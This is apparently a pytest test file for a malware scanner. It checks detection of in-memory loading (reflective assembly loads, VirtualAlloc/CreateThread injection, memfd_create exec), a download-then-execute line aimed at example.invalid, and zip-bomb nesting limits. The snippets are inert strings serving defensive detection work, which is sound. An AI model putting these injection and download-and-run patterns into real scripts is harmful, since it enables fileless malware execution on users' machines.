"""Phase 3C detection gaps: in-memory loading signals and deeper archive nesting with shared total limits.
Inert text only; every pattern is built from pieces."""

from __future__ import annotations

import io
import time
import tracemalloc
import zipfile

import pytest

from sentinel.evaluation import j
from sentinel.scanner import archive as A
from sentinel.scanner import behavior as B
from sentinel.scanner.filetype import sniff


def kinds(name: str, text: str) -> set[str]:
    return {f.info["behavior"] for f in B.analyse(name, text.encode())}


WC = j("System.Net.", "Web", "Client")
DD = j("Download", "Data")


@pytest.mark.parametrize("name,text", [
    ("a.ps1", f"$b = [Convert]::FromBase64String($s)\n[{j('Reflection.', 'Assembly]::', 'Load')}($b)"),
    ("b.ps1", f"[System.{j('Reflection.', 'Assembly]::', 'Load')}( $bytes ).EntryPoint.Invoke($null,$null)"),
    ("c.ps1", f"$a = [AppDomain]::{j('Current', 'Domain.', 'Load')}($r.Content)"),
    ("d.ps1", f"$p = [K]::{j('Virtual', 'Alloc')}(0,4096,0x3000,0x40)\n[K]::{j('Create', 'Thread')}(0,0,$p,0,0,0)"),
    ("e.ps1", f"$t=[K]::{j('Create', 'Remote', 'Thread')}(...)\n$m=[K]::{j('Virtual', 'Alloc', 'Ex')}($h,0,1,0x3000,0x40)"),
    ("f.js", f"var o = f.{j('Deserialize', '_2')}(s);"),
    ("g.sh", f"python3 -c \"import os; fd=os.{j('memfd', '_create')}('x',0); os.execv('/proc/self/fd/%d' % fd, [])\""),
    ("h.ps1", j("Invoke-", "Reflective", "PE", "Injection") + " -PEBytes $b"),
])
def test_memory_load_signal(name, text):
    assert "memory_load" in kinds(name, text)


@pytest.mark.parametrize("name,text", [
    ("a.ps1", f"[void][{j('Reflection.', 'Assembly]::', 'Load')}WithPartialName('System.Windows.Forms')"),
    ("b.ps1", f"[{j('Reflection.', 'Assembly]::', 'Load')}('System.Web, Version=4.0.0.0, Culture=neutral')"),
    ("c.ps1", f"[{j('Reflection.', 'Assembly]::', 'Load')}(\"System.Drawing\")"),
    ("d.ps1", f"[{j('Reflection.', 'Assembly]::', 'Load')}File('C:\\\\Program Files\\\\Vendor\\\\x.dll')"),
    ("e.ps1", "Add-Type -AssemblyName PresentationFramework"),
    ("f.ps1", f"# {j('Virtual', 'Alloc')} is mentioned in a comment, with no thread or delegate"),
    ("g.sh", f"# {j('memfd', '_create')} is used by container runtimes"),
    ("h.txt", f"[{j('Reflection.', 'Assembly]::', 'Load')}($b)"),  # not a script: never analysed
])
def test_memory_load_lookalikes_stay_quiet(name, text):
    assert "memory_load" not in kinds(name, text)


def test_download_then_memory_load_counts_as_download_execute():
    text = (f"$d = (New-Object {WC}).{DD}('https://example.invalid/m')\n"
            f"[{j('Reflection.', 'Assembly]::', 'Load')}($d).EntryPoint.Invoke($null, $null)")
    assert kinds("x.ps1", text) == {"download_execute", "memory_load"}
    # a download alone, or a by-name load next to a download, is neither
    assert kinds("y.ps1", f"$d = (New-Object {WC}).{DD}('https://example.invalid/m')") == set()
    assert kinds("z.ps1", f"$d = (New-Object {WC}).{DD}('https://x.invalid/r.csv')\n"
                          f"[{j('Reflection.', 'Assembly]::', 'Load')}('System.Web')") == set()


def test_memory_pattern_is_linear_on_large_input():
    """The guard is against super-linear (backtracking) patterns, so check how the time GROWS, not a stopwatch
    limit: a fixed 2 s bound failed on a busy machine although the scan is linear (about 0.55 s here for
    300k lines). Four times the input must take well under 16x (quadratic) the time; linear is about 4x.
    Best of three at each size, so a burst of load on one run does not decide the ratio."""
    def best(n: int) -> float:
        big = ("x = 1\n" * n) + j("Virtual", "Alloc")
        times = []
        for _ in range(3):
            t = time.perf_counter()
            kinds("big.ps1", big)
            times.append(time.perf_counter() - t)
        return min(times)
    small, large = best(50_000), best(200_000)
    assert large / small < 9, (small, large)


# ---- nesting ----------------------------------------------------------------------------------
def zbytes(members: dict[str, bytes]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for n, d in members.items():
            z.writestr(n, d)
    return buf.getvalue()


def nest(levels: int, name: str, data: bytes) -> bytes:
    blob = zbytes({name: data})
    for i in range(levels - 1):
        blob = zbytes({f"l{i}.zip": blob})
    return blob


def run(blob: bytes, lim: A.Limits) -> tuple[list, A.Inspection, list[str]]:
    seen: list[str] = []

    def analyze(member: str, data: bytes):
        seen.append(member)
        return []

    findings, st, _ = A.inspect(blob, sniff(blob[:4096], "t.zip"), "t.zip", lim, analyze)
    return findings, st, seen


def test_default_depth_reaches_five_levels():
    assert A.Limits().max_depth == 5
    _, st, seen = run(nest(5, "deep.txt", b"x"), A.Limits(deadline=time.monotonic() + 10))
    assert any(s.endswith("deep.txt") for s in seen) and not st.too_deep


def test_too_deep_is_a_signal_and_configured_depth_is_capped():
    findings, st, _ = run(nest(12, "deep.txt", b"x"), A.Limits(max_depth=50, deadline=time.monotonic() + 10))
    assert st.too_deep
    f = [x for x in findings if x.check == "archive_too_deep"]
    assert f and f[0].points == A.SCORE_TOO_DEEP and "deeper than 8" in f[0].reason


def test_limits_are_shared_across_levels():
    """A wide-and-deep archive: the entry count and byte budget are totals over all levels, so depth 5 does
    not multiply the work by 5."""
    leaf = {f"f{i}.bin": b"\0" * 200_000 for i in range(40)}
    level = zbytes(leaf)
    for _ in range(4):
        level = zbytes({f"copy{i}.zip": level for i in range(6)})
    # The deadline is only a guard against a hang: what must stop the bomb is the entry and byte limits, which
    # `not st.timed_out` checks directly (a stopwatch bound here measured the machine's load, not the limits).
    lim = A.Limits(max_entries=300, max_total=32 * 1024 * 1024, deadline=time.monotonic() + 120)
    tracemalloc.start()
    _, st, seen = run(level, lim)
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()
    assert st.members <= 301 and st.bytes_out <= 32 * 1024 * 1024
    assert peak < 256 * 1024 * 1024 and not st.timed_out, st.notes
    assert st.notes  # some limit (entries, bytes or ratio) stopped it, with a note saying which


def test_heldout_3c_is_separate_and_inert():
    from sentinel.evaluation import CLEAN, MALICIOUS, corpus
    from sentinel.evaluation_heldout import heldout
    from sentinel.evaluation_heldout_3c import heldout_3c

    s3 = heldout_3c()
    assert {s.label for s in s3} == {MALICIOUS, CLEAN} and len(s3) >= 15
    others = {s.name for s in corpus() + heldout()}
    assert not {s.name for s in s3} & others
    for s in s3:
        assert b"https://" not in s.data or b"example.invalid" in s.data
